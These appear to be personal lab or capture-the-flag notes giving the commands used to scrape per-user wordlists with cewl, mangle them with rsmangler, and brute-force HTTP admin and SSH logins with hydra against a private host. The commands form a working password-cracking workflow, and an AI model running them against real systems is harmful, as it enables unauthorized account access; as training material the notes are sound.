## Cewl
* `sudo cewl -d 1 http://10.0.5.21/bios/samwise | egrep '^[A-Z]' >> samwise.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/pippin | egrep '^[A-Z]' >> pippin.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/bilbo| egrep '^[A-Z]' >> bilbo.small.txt`
* `sudo cewl -d 1 http://10.0.5.21/bios/frodo | egrep '^[A-Z]' >> frodo.small.txt`

## Rsmangler
* `rsmangler --file samwise.small.txt -x 12 -m 9 -l -u --output samwise.mangled.txt`
* `rsmangler --file pippin.small.txt -x 12 -m 9 -l -u --output pippin.mangled.txt`
* `rsmangler --file bilbo.small.txt -x 12 -m 9  -l -u --output bilbo.mangled.txt`
* `rsmangler --file frodo.small.txt -x 12 -m 9 -l -u --output frodo.mangled.txt`
### Flags
* -x is the max word length
* -m is the minimum word length
* -l is lowercase words
* -u is uppercase words
## Hydra 
* `sudo hydra -l samwise -P samwise.mangled.txt -s 80 -f 10.0.5.21 http-get "/admin/"`
* This was the command used for cracking the HTTP passwords. 
## Bruteforcing (SSH)
* `sudo hydra -l firstname.lastname -P wordlist.txt 10.0.5.21 -t 4 ssh`
* This process can take awhile even with a well filtered wordlist, so be patient, and let it run. 

## Notes
* Be careful of what you type when doing cewl. I had mistyped https, instead of using http, and it didn't work.



